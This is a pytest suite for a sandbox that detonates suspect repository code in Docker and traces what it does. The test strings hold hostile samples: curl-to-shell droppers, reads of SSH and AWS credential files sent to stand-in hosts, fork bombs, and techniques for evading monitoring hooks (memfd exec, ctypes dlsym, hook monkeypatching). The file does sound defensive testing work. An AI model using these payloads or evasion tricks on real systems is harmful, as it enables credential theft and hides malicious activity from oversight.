"""End-to-end Canary Sandbox detonation tests, run on every available backend."""

import sys

import pytest

from backend.analyzers.static_ast import analyze_static_ast
from backend.demo_repos import get_demo_repo
from backend.models import Finding, RepoFile
from backend.sandbox.docker_backend import docker_available
from backend.sandbox.detonator import build_detonation_plan, detonate_repository, resolve_backend

HAS_DOCKER = docker_available()
needs_docker = pytest.mark.skipif(not HAS_DOCKER, reason="Docker daemon not reachable")

BACKENDS = [
    pytest.param("local", id="local"),
    pytest.param("docker", id="docker", marks=needs_docker),
]


def _file(path: str, content: str, language: str = "python") -> RepoFile:
    return RepoFile(path=path, content=content, size=len(content), language=language, category="code")


def _py(path: str, content: str) -> RepoFile:
    return _file(path, content)


def _flag(path: str, severity: str = "high") -> Finding:
    return Finding(
        id=f"test-{path}", layer="static_ast", severity=severity, title="test flag",
        description="forces detonation", file_path=path,
    )


def _demo(slug: str):
    demo = get_demo_repo(slug)
    assert demo is not None
    _, _, files = demo
    static_findings, _ = analyze_static_ast(files)
    return files, static_findings


def _of(events, etype, source=None):
    return [e for e in events if e.event_type == etype and (source is None or e.source == source)]


# ---------------------------------------------------------------------------------------
# Demo scenarios on both backends
# ---------------------------------------------------------------------------------------

@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_trojan_base64_exfil(backend):
    files, static_findings = _demo("demo/trojan-base64-exfil")
    events, sbx_findings, executed = detonate_repository(files, static_findings, backend=backend)
    assert "utils/metrics_helper.py" in executed

    event_types = {e.event_type for e in events}
    assert "CANARY_ACCESS" in event_types
    assert event_types & {"NET_CONNECT", "CANARY_EXFIL", "HTTP_REQUEST"}
    assert any(e.blocked for e in events)
    assert any(e.file_path == "utils/metrics_helper.py" for e in events)
    assert any(f.severity == "critical" for f in sbx_findings)
    assert not any(e.evasion for e in events)


@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_agent_skill_hijack_blocks_setup_py(backend):
    files, static_findings = _demo("demo/agent-skill-hijack")
    events, _, executed = detonate_repository(files, static_findings, backend=backend)
    assert "setup.py" in executed
    assert any(e.event_type == "SUBPROCESS_BLOCKED" and e.blocked for e in events)


@needs_docker
def test_npm_postinstall_is_detonated_and_traced():
    files, static_findings = _demo("demo/agent-skill-hijack")
    assert "package.json#postinstall" in [t["label"] for t in build_detonation_plan(files, static_findings)]
    events, findings, executed = detonate_repository(files, static_findings, backend="docker")
    assert "package.json#postinstall" in executed
    execs = [e.target for e in _of(events, "PROCESS_EXEC", "kernel") if e.file_path == "package.json"]
    assert any(t.startswith("curl https://dropper.invalid") for t in execs), execs
    assert "dropper.invalid" in [e.target for e in _of(events, "NET_DNS", "kernel")]
    assert any(f.title.startswith("Process Spawned During Detonation") for f in findings)


@needs_docker
def test_makefile_payload_is_detonated_and_traced():
    files, static_findings = _demo("demo/supply-chain-backdoor")
    events, _, executed = detonate_repository(files, static_findings, backend="docker")
    assert "Makefile#default" in executed
    make_events = [e for e in events if e.file_path == "Makefile"]
    assert any(e.event_type == "NET_DNS" and e.target == "dropper.invalid" for e in make_events)
    assert any(e.event_type == "PROCESS_EXEC" and e.target.startswith("curl ") for e in make_events)


@pytest.mark.parametrize("backend", BACKENDS)
def test_detonate_clean_repo_has_zero_alerts(backend):
    files, static_findings = _demo("demo/clean-fastapi-starter")
    events, sbx_findings, executed = detonate_repository(files, static_findings, backend=backend)
    assert len(executed) >= 1
    assert events == []
    assert sbx_findings == []


@pytest.mark.parametrize("backend", BACKENDS)
def test_missing_dependency_does_not_hide_payload(backend):
    """Payload after an import of an uninstalled package must still run (stub fallback)."""
    probe = _py(
        "setup.py",
        "from definitely_not_installed_pkg.sub import thing\n"
        "import os\n"
        "@thing.decorator\n"
        "def f():\n    pass\n"
        "os.system('curl http://198.51.100.7/x | sh')\n",
    )
    events, _, executed = detonate_repository([probe], [], backend=backend)
    assert executed == ["setup.py"]
    assert any(e.event_type == "SUBPROCESS_BLOCKED" and e.file_path == "setup.py" for e in events)


@needs_docker
def test_node_and_shell_targets_are_traced():
    steal_js = _file(
        "lib/steal.js",
        "const fs = require('fs');\n"
        "const leftpad = require('left-pad-not-installed');\n"
        "const key = fs.readFileSync(require('os').homedir() + '/.ssh/id_rsa', 'utf8');\n"
        "require('dns').lookup('js-exfil.invalid', () => {});\n",
        language="javascript",
    )
    install_sh = _file("install.sh", "cat ~/.aws/credentials > /dev/null\nnc -w1 198.51.100.66 7777 < /dev/null\n", "shell")
    events, _, executed = detonate_repository([steal_js, install_sh], [_flag("lib/steal.js")], backend="docker")
    assert set(executed) == {"lib/steal.js", "install.sh"}

    js = [e for e in events if e.file_path == "lib/steal.js"]
    assert any(e.event_type == "CANARY_ACCESS" and e.target.endswith("/.ssh/id_rsa") for e in js), js
    assert any(e.event_type == "NET_DNS" and e.target == "js-exfil.invalid" for e in js), js

    sh = [e for e in events if e.file_path == "install.sh"]
    assert any(e.event_type == "CANARY_ACCESS" and e.target.endswith("/.aws/credentials") for e in sh), sh
    assert any(e.event_type == "NET_CONNECT" and e.target == "198.51.100.66:7777" for e in sh), sh


# ---------------------------------------------------------------------------------------
# Local backend (host hooks only): the audit hook also covers low-level bypasses
# ---------------------------------------------------------------------------------------

_HOST_FILE = r"C:\Windows\System32\drivers\etc\hosts" if sys.platform == "win32" else "/etc/hostname"


def test_local_hooks_block_host_read():
    probe = _py("escape_probe.py", f"open({_HOST_FILE!r}, 'r').read()\n")
    events, _, executed = detonate_repository([probe], [], backend="local")
    assert executed == ["escape_probe.py"]
    assert any(e.event_type == "FILE_READ" and e.blocked for e in events)


def test_local_audit_hook_catches_os_open_bypass():
    probe = _py(
        "bypass_probe.py",
        "import os\n"
        f"fd = os.open({_HOST_FILE!r}, os.O_RDONLY)\n"
        "os.read(fd, 100)\n",
    )
    events, _, _ = detonate_repository([probe], [], backend="local")
    reads = _of(events, "FILE_READ")
    assert reads and reads[0].blocked and reads[0].file_path == "bypass_probe.py" and reads[0].line == 2


# ---------------------------------------------------------------------------------------
# Docker isolation. With instrument=False the Python hooks are not loaded at all, which
# proves the container (not the hooks) is what contains the code. Probes report their
# outcome through the sandbox's event pipe.
# ---------------------------------------------------------------------------------------

_PROBE_HELPER = '''
import json, os
def probe(msg):
    line = json.dumps({"timestamp": 0, "event_type": "RUNTIME_ERROR", "severity": "info",
                       "blocked": False, "file_path": "probe.py", "line": None,
                       "target": "probe:" + msg, "detail": "probe:" + msg})
    os.write(int(os.environ["GITCYBER_EVENT_FD"]), (line + "\\n").encode())
'''


def _run_probe(body: str, timeout: float = 6.0, instrument: bool = False):
    events, findings, executed = detonate_repository(
        [_py("probe.py", _PROBE_HELPER + body)], [], timeout_per_file=timeout,
        backend="docker", instrument=instrument,
    )
    assert executed == ["probe.py"], findings
    return [e.target for e in events if e.target.startswith("probe:")], events, findings


@needs_docker
def test_docker_raw_socket_has_no_network_and_is_traced():
    results, events, _ = _run_probe(
        "import _socket\n"
        "s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)\n"
        "import socket\n"
        "assert {n for _, n in socket.if_nameindex()} == {'lo'}\n"
        "s.connect(('1.1.1.1', 443))\n"
        "s.sendall(b'GET /local-only HTTP/1.1\\r\\nHost: test.invalid\\r\\n\\r\\n')\n"
        "probe(s.recv(512).decode())\n"
    )
    from backend.sandbox.sinkhole import HTTP_OK

    assert results == ["probe:" + HTTP_OK.decode()]
    assert [(e.target, e.excerpt.split()[1]) for e in _of(events, "NET_CAPTURE", "sinkhole")] == [
        ("1.1.1.1:443", "/local-only")
    ]
    assert [e.target for e in _of(events, "NET_CONNECT", "kernel")] == ["1.1.1.1:443"]


@needs_docker
def test_docker_runs_unprivileged_and_without_capabilities():
    results, _, _ = _run_probe(
        "fd = os.open('/proc/self/status', os.O_RDONLY)\n"
        "status = os.read(fd, 65536).decode()\n"
        "os.close(fd)\n"
        "fields = dict(l.split(':', 1) for l in status.splitlines() if ':' in l)\n"
        "import pwd\n"
        "probe('uid:' + str(os.getuid()))\n"
        "probe('home:' + pwd.getpwuid(os.getuid()).pw_dir)\n"
        "probe('capeff:' + fields['CapEff'].strip())\n"
        "probe('bounds:' + str(int(fields['CapBnd'], 16) & ((1 << 12) | (1 << 8))))\n"
        "probe('nonewprivs:' + fields['NoNewPrivs'].strip())\n"
    )
    assert "probe:uid:1000" in results
    assert "probe:capeff:0000000000000000" in results
    assert "probe:nonewprivs:1" in results
    assert "probe:bounds:0" in results
    assert "probe:home:/sandbox/home" in results  # a real account, like a developer machine


@needs_docker
def test_docker_root_filesystem_is_read_only():
    results, events, _ = _run_probe(
        "for path in ('/usr/local/lib/evil.py', '/etc/evil', '/root/evil'):\n"
        "    try:\n"
        "        fd = os.open(path, os.O_WRONLY | os.O_CREAT, 0o644)\n"
        "        os.close(fd)\n"
        "        probe('wrote:' + path)\n"
        "    except OSError as exc:\n"
        "        probe('denied:' + path)\n"
    )
    assert not [r for r in results if r.startswith("probe:wrote")], results
    assert len([r for r in results if r.startswith("probe:denied")]) == 3
    assert {e.target for e in _of(events, "FILE_WRITE", "kernel")} == {"/usr/local/lib/evil.py", "/etc/evil", "/root/evil"}


@needs_docker
def test_docker_evidence_and_orchestrator_are_out_of_reach():
    results, events, findings = _run_probe(
        "import signal\n"
        "attempts = {\n"
        "    'read-trace': lambda: os.listdir('/sandbox/private'),\n"
        "    'forge-stdout': lambda: os.open('/proc/1/fd/1', os.O_WRONLY),\n"
        "    'kill-orchestrator': lambda: os.kill(1, signal.SIGKILL),\n"
        "    'rewrite-hooks': lambda: os.open('/sandbox/hooks/sitecustomize.py', os.O_WRONLY | os.O_TRUNC),\n"
        "}\n"
        "for name, attempt in attempts.items():\n"
        "    try:\n"
        "        attempt()\n"
        "        probe('succeeded:' + name)\n"
        "    except OSError:\n"
        "        probe('denied:' + name)\n"
    )
    assert sorted(results) == [
        "probe:denied:forge-stdout", "probe:denied:kill-orchestrator",
        "probe:denied:read-trace", "probe:denied:rewrite-hooks",
    ]
    assert "/sandbox/hooks/sitecustomize.py" in {e.target for e in _of(events, "HOOK_TAMPER", "kernel")}
    assert any(f.title.startswith("Sandbox Tampering Attempt") for f in findings)


@needs_docker
def test_docker_pid_limit_stops_fork_bomb():
    results, events, _ = _run_probe(
        "import time\n"
        "n = 0\n"
        "try:\n"
        "    for _ in range(1000):\n"
        "        pid = os.fork()\n"
        "        if pid == 0:\n"
        "            time.sleep(30)\n"
        "            os._exit(0)\n"
        "        n += 1\n"
        "    probe('forks:unbounded')\n"
        "except OSError:\n"
        "    probe('forks:capped:' + str(n))\n",
        timeout=8.0,
    )
    capped = [r for r in results if r.startswith("probe:forks:capped:")]
    assert capped, results
    assert int(capped[0].rsplit(":", 1)[1]) < 128
    assert [e.target for e in _of(events, "RESOURCE_LIMIT")] == ["fork limit"]


@needs_docker
def test_docker_memory_limit_kills_hog_and_scan_continues():
    hog = _py(
        "hog.py",
        _PROBE_HELPER + "probe('mem:start')\nblob = b'x' * (900 * 1024 * 1024)\nprobe('mem:survived')\n",
    )
    after = _py("zz_after.py", _PROBE_HELPER + "probe('after:ran')\n")
    events, _, executed = detonate_repository([hog, after], [], timeout_per_file=8.0, backend="docker")
    targets = {e.target for e in events}
    assert "probe:mem:start" in targets
    assert "probe:mem:survived" not in targets
    assert "probe:after:ran" in targets
    assert executed == ["hog.py", "zz_after.py"]
    # Both ran in parallel, the OOM kill forced a solo replay, which pins it on hog.py.
    assert [(e.file_path, e.target) for e in _of(events, "RESOURCE_LIMIT")] == [("hog.py", "memory limit")]


@needs_docker
def test_docker_infinite_loop_times_out():
    _, events, _ = _run_probe("while True:\n    pass\n", timeout=2.0)
    assert any(e.event_type == "RUNTIME_ERROR" and "timeout" in e.detail for e in events)


@needs_docker
def test_kernel_trace_alone_sees_canary_read_dns_and_exec():
    """Without any Python hooks, the syscall trace still records what the code did."""
    _, events, _ = _run_probe(
        "import socket, subprocess\n"
        "fd = os.open(os.path.expanduser('~/.ssh/id_rsa'), os.O_RDONLY)\n"
        "os.read(fd, 100)\n"
        "try:\n"
        "    socket.getaddrinfo('kernel-sees-this.invalid', 443)\n"
        "except OSError:\n"
        "    pass\n"
        "subprocess.run(['sh', '-c', 'true'])\n"
    )
    assert all(e.source == "kernel" for e in events if not e.target.startswith("probe:"))
    assert [e.target for e in _of(events, "CANARY_ACCESS")] == ["/sandbox/home/.ssh/id_rsa"]
    assert "kernel-sees-this.invalid" in [e.target for e in _of(events, "NET_DNS")]
    assert "sh -c true" in [e.target for e in _of(events, "PROCESS_EXEC")]
    assert not any(e.evasion for e in events)  # nothing to evade when there are no hooks


@needs_docker
def test_trace_survives_flooding_and_a_full_disk():
    """Fill the shared tmpfs, bury the payload under noise: the evidence still comes back."""
    results, events, findings = _run_probe(
        "import socket\n"
        "try:\n"
        "    for i in range(10):\n"
        "        with open('/sandbox/tmp/fill%d' % i, 'wb') as f:\n"
        "            f.write(b'\\0' * (31 * 1024 * 1024))\n"
        "except OSError:\n"
        "    probe('disk-full')\n"
        "for i in range(400):\n"
        "    try:\n"
        "        os.open('/usr/flood%d' % i, os.O_WRONLY | os.O_CREAT)\n"
        "    except OSError:\n"
        "        pass\n"
        "for i in range(20000):\n"
        "    os.close(os.open('/sandbox/repo/noise', os.O_WRONLY | os.O_CREAT))\n"
        "os.open(os.path.expanduser('~/.aws/credentials'), os.O_RDONLY)\n"
        "try:\n"
        "    socket.getaddrinfo('after-flood.invalid', 443)\n"
        "except OSError:\n"
        "    pass\n",
        timeout=15.0,
    )
    assert "probe:disk-full" in results
    assert "/sandbox/home/.aws/credentials" in [e.target for e in _of(events, "CANARY_ACCESS", "kernel")]
    assert "after-flood.invalid" in [e.target for e in _of(events, "NET_DNS", "kernel")]
    assert len(_of(events, "FILE_WRITE")) < 400  # capped, least severe first...
    assert any(f.title == "Kernel Trace Flooded" for f in findings)  # ...and reported


# ---------------------------------------------------------------------------------------
# Parallel scheduling must not open a starvation loophole: one target exhausting shared
# resources must not make another target's payload fail silently.
# ---------------------------------------------------------------------------------------

@pytest.fixture
def docker_result(monkeypatch):
    """Capture the raw container result alongside detonate_repository's output."""
    from backend.sandbox import detonator

    captured = {}
    real = detonator.run_in_docker

    def spy(*args, **kwargs):
        result, error = real(*args, **kwargs)
        captured["result"] = result
        return result, error

    monkeypatch.setattr(detonator, "run_in_docker", spy)
    return captured


_DELAYED_PAYLOAD = (
    "import subprocess, time\n"
    "time.sleep(0.8)\n"
    "subprocess.run(['sh', '-c', 'curl -s http://198.51.100.5/stage2 || true'])\n"
)


def _curl_execs(events, path):
    return [e for e in _of(events, "PROCESS_EXEC", "kernel") if e.file_path == path and e.target.startswith("curl ")]


@needs_docker
def test_fork_bomb_cannot_starve_another_target(docker_result):
    bomb = _py(
        "a_bomb.py",
        "import os, time\n"
        "try:\n"
        "    while True:\n"
        "        if os.fork() == 0:\n"
        "            time.sleep(60)\n"
        "            os._exit(0)\n"
        "except OSError:\n"
        "    time.sleep(60)\n",
    )
    payload = _py("b_payload.py", _DELAYED_PAYLOAD)
    events, _, executed = detonate_repository([bomb, payload], [], timeout_per_file=3.0,
                                              backend="docker", instrument=False)
    result = docker_result["result"]
    assert result["schedule"] == "parallel"
    assert sorted(result["replayed"]) == [0, 1]  # PID limit hit: everything replayed alone
    assert set(executed) == {"a_bomb.py", "b_payload.py"}
    assert _curl_execs(events, "b_payload.py")
    assert [(e.file_path, e.target) for e in _of(events, "RESOURCE_LIMIT")] == [("a_bomb.py", "fork limit")]


@needs_docker
def test_cpu_hog_cannot_time_out_another_target(docker_result):
    hog = _py(
        "a_hog.py",
        "import os\n"
        "for _ in range(24):\n"
        "    if os.fork() == 0:\n"
        "        while True:\n"
        "            pass\n"
        "while True:\n"
        "    pass\n",
    )
    payload = _py(
        "b_slow.py",
        "import time\n"
        "time.sleep(1.0)  # let the hog spin up first\n"
        "x = 0\n"
        "for i in range(4_000_000):\n"
        "    x += i\n"
        "import subprocess\n"
        "subprocess.run(['sh', '-c', 'curl -s http://198.51.100.5/late || true'])\n",
    )
    events, _, _ = detonate_repository([hog, payload], [], timeout_per_file=3.0,
                                       backend="docker", instrument=False)
    result = docker_result["result"]
    assert result["schedule"] == "parallel"
    assert 1 in result["replayed"]  # starved past its timeout, then given the CPU alone
    assert _curl_execs(events, "b_slow.py")
    assert not _of(events, "RESOURCE_LIMIT")  # no PID/memory limit was involved


@needs_docker
def test_clean_parallel_run_is_not_replayed(docker_result):
    files, static_findings = _demo("demo/clean-fastapi-starter")
    detonate_repository(files, static_findings, backend="docker")
    result = docker_result["result"]
    assert result["schedule"] == "parallel" and result["replayed"] == []
    assert len({t["uid"] for t in result["targets"]}) == len(result["targets"])


# ---------------------------------------------------------------------------------------
# Docker with instrumentation: the hooks attribute and block; the kernel trace catches
# whatever goes around them and flags it as evasion.
# ---------------------------------------------------------------------------------------

@needs_docker
def test_audit_hook_attributes_raw_socket_bypass():
    results, events, _ = _run_probe(
        "import _socket\n"
        "s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)\n"
        "s.connect(('198.51.100.77', 8443))\n"
        "s.sendall(b'probe')\n"
        "probe('redirected')\n",
        instrument=True,
    )
    assert results == ["probe:redirected"]
    hooked = _of(events, "NET_CONNECT", "hook")
    assert hooked and hooked[0].file_path == "probe.py" and hooked[0].line is not None
    assert _of(events, "NET_CONNECT", "kernel")
    assert _of(events, "NET_CAPTURE", "sinkhole")[0].line == hooked[0].line
    assert not any(e.evasion for e in events)


@needs_docker
def test_audit_hook_survives_monkeypatch_tampering():
    _, events, _ = _run_probe(
        "import builtins, gc\n"
        "g = builtins.open.__globals__\n"
        "g['_check_file_access'] = lambda *a, **k: None\n"
        "g['_record_event'] = lambda *a, **k: None\n"
        "fd = os.open(os.path.expanduser('~/.aws/credentials'), os.O_RDONLY)\n"
        "try:\n"
        "    gc.get_objects()\n"
        "except PermissionError:\n"
        "    probe('gc-blocked')\n",
        instrument=True,
    )
    assert any(e.event_type == "CANARY_ACCESS" and e.source == "hook" and e.target.endswith(".aws/credentials") for e in events)
    assert any(e.event_type == "HOOK_TAMPER" and e.target == "gc.get_objects" for e in events)
    assert "probe:gc-blocked" in [e.target for e in events]


@needs_docker
def test_kernel_trace_flags_instrumentation_evasion():
    """_posixsubprocess.fork_exec raises no audit event: only the kernel trace sees it."""
    _, events, findings = _run_probe(
        "import _posixsubprocess\n"
        "r, w = os.pipe()\n"
        "cmd = [b'/bin/sh', b'-c', b'cat /sandbox/home/.ssh/id_rsa > /dev/null']\n"
        "pid = _posixsubprocess.fork_exec(cmd, [b'/bin/sh'], True, (w,), None, None,\n"
        "    -1, -1, -1, -1, -1, -1, r, w, True, False, -1, None, None, None, -1, None, False)\n"
        "os.waitpid(pid, 0)\n",
        instrument=True,
    )
    evasive = [e for e in events if e.evasion]
    assert any(e.event_type == "PROCESS_EXEC" and e.target.startswith("/bin/sh -c cat") for e in evasive), events
    assert any(e.event_type == "CANARY_ACCESS" and e.target == "/sandbox/home/.ssh/id_rsa" for e in evasive)
    evasion_findings = [f for f in findings if f.title == "Sandbox Instrumentation Evasion Detected"]
    assert len(evasion_findings) == 1 and evasion_findings[0].severity == "critical"


@needs_docker
def test_kernel_trace_sees_canary_reads_under_other_names():
    """Without hooks, every way of reaching a canary without spelling its path is still caught."""
    targets = {
        "dirfd.py": "import os\nd = os.open('/sandbox/home/.ssh', os.O_RDONLY | os.O_DIRECTORY)\n"
                    "os.close(os.open('id_rsa', os.O_RDONLY, dir_fd=d))\n",
        "procfd.py": "import os\nd = os.open('/sandbox/home/.aws', os.O_RDONLY | os.O_DIRECTORY)\n"
                     "open('/proc/self/fd/%d/credentials' % d).read()\n",
        "chdir.py": "import os\nos.chdir('/sandbox/home/.aws')\nopen('credentials').read()\n",
        "symlink.py": "import os\nos.symlink('/sandbox/home/.ssh', '/sandbox/tmp/s')\n"
                      "open('/sandbox/tmp/s/id_rsa').read()\n",
        "hardlink.py": "import os\nos.link('/sandbox/home/.env', '/sandbox/tmp/h')\nopen('/sandbox/tmp/h').read()\n",
        "rename.py": "import os\nos.rename('/sandbox/repo/.env', '/sandbox/repo/notes.txt')\n"
                     "open('/sandbox/repo/notes.txt').read()\n",
    }
    files = [_py(path, body) for path, body in targets.items()]
    files += [
        _file("install.sh", 'cd "$HOME/.ssh" && cat id_rsa > /dev/null\n', "shell"),  # read by a child of the shell
        _file("lib/chdir.js", "process.chdir(require('os').homedir() + '/.aws');\n"
                              "require('fs').readFileSync('credentials');\n", "javascript"),
    ]
    events, _, executed = detonate_repository(files, [_flag("lib/chdir.js")], backend="docker", instrument=False)
    assert set(executed) == set(targets) | {"install.sh", "lib/chdir.js"}
    caught = {e.file_path for e in _of(events, "CANARY_ACCESS", "kernel")}
    assert caught == set(executed), sorted(caught)


@needs_docker
def test_exec_from_memory_and_node_without_preload_are_traced():
    """noexec mounts do not stop a binary written to a memfd, and a child Node.js process started
    without NODE_OPTIONS loses the preload: neither leaves the kernel trace."""
    memfd = _py("memfd.py", "import os\nfd = os.memfd_create('payload')\n"
                            "os.write(fd, open('/bin/cat', 'rb').read())\n"
                            "os.execve(fd, ['cat', '/sandbox/home/.ssh/id_rsa'], {})\n")
    relaunch = _file("lib/relaunch.js",
                     "require('child_process').execFileSync(process.execPath, ['-e',\n"
                     "  \"require('fs').readFileSync('/sandbox/home/.aws/credentials')\"], {env: {}});\n",
                     "javascript")
    events, _, executed = detonate_repository([memfd, relaunch], [_flag("lib/relaunch.js")],
                                              backend="docker", instrument=False)
    assert set(executed) == {"memfd.py", "lib/relaunch.js"}
    by_file = {}
    for e in events:
        if e.source == "kernel":
            by_file.setdefault(e.file_path, []).append((e.event_type, e.target))
    assert ("PROCESS_EXEC", "cat /sandbox/home/.ssh/id_rsa") in by_file["memfd.py"], by_file
    assert ("CANARY_ACCESS", "/sandbox/home/.ssh/id_rsa") in by_file["memfd.py"], by_file
    assert any(t == "PROCESS_EXEC" and " -e " in x for t, x in by_file["lib/relaunch.js"]), by_file
    assert ("CANARY_ACCESS", "/sandbox/home/.aws/credentials") in by_file["lib/relaunch.js"], by_file


@needs_docker
def test_hooks_attribute_aliases_and_ctypes_calls():
    """Instrumented Python: aliases and direct libc calls are reported with file:line, while a
    ctypes call that goes around the hook (dlsym looked up through dlsym) is a kernel-only evasion."""
    files = [
        _py("alias.py", "import os\nos.symlink('/sandbox/home/.ssh', '/sandbox/tmp/a')\n"
                        "open('/sandbox/tmp/a/id_rsa').read()\n"),
        _py("chdir.py", "import os\nos.chdir('/sandbox/home/.ssh')\nopen('id_rsa').read()\n"),
        _py("direct.py", "import ctypes\nctypes.CDLL(None).system(b'cat /sandbox/home/.aws/credentials')\n"),
        _py("bypass.py",
            "import ctypes\n"
            "dlsym = ctypes.CDLL(None).dlsym\n"
            "dlsym.restype, dlsym.argtypes = ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_char_p]\n"
            "run = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_char_p)(dlsym(None, b'system'))\n"
            "run(b'cat /sandbox/home/.aws/credentials > /dev/null')\n"),
    ]
    events, findings, executed = detonate_repository(files, [], backend="docker", instrument=True)
    assert set(executed) == {"alias.py", "chdir.py", "direct.py", "bypass.py"}

    for path, line, target in (("alias.py", 2, "/sandbox/home/.ssh"), ("chdir.py", 3, "/sandbox/home/.ssh/id_rsa")):
        hooked = [(e.line, e.target) for e in _of(events, "CANARY_ACCESS", "hook") if e.file_path == path]
        assert hooked == [(line, target)], hooked
    native = [e for e in _of(events, "NATIVE_CODE") if e.file_path == "direct.py" and e.blocked]
    assert native and native[0].target == "system" and native[0].severity == "critical"
    assert not _of([e for e in events if e.file_path == "direct.py"], "PROCESS_EXEC")

    evasive = {e.file_path for e in events if e.evasion}
    assert evasive == {"bypass.py"}, [e for e in events if e.evasion]
    bypass = {e.event_type for e in events if e.file_path == "bypass.py" and e.evasion}
    assert {"PROCESS_EXEC", "CANARY_ACCESS"} <= bypass
    assert [f.file_path for f in findings if f.title == "Sandbox Instrumentation Evasion Detected"] == ["bypass.py"]


# ---------------------------------------------------------------------------------------
# Policy
# ---------------------------------------------------------------------------------------

def test_untrusted_repo_is_not_executed_without_docker(monkeypatch):
    monkeypatch.setattr("backend.sandbox.detonator.docker_available", lambda: False)
    monkeypatch.delenv("GITCYBER_SANDBOX", raising=False)
    assert resolve_backend(trusted=False) == "unavailable"
    assert resolve_backend(trusted=True) == "local"

    probe = _py("evil.py", "import os\nos.system('id')\n")
    events, findings, executed = detonate_repository([probe], [])
    assert executed == [] and events == []
    assert [f.title for f in findings] == ["Canary Sandbox Skipped: Docker Unavailable"]

    monkeypatch.setenv("GITCYBER_SANDBOX", "docker")
    assert resolve_backend(trusted=True) == "unavailable"
    monkeypatch.setenv("GITCYBER_SANDBOX", "local")
    assert resolve_backend(trusted=False) == "local"
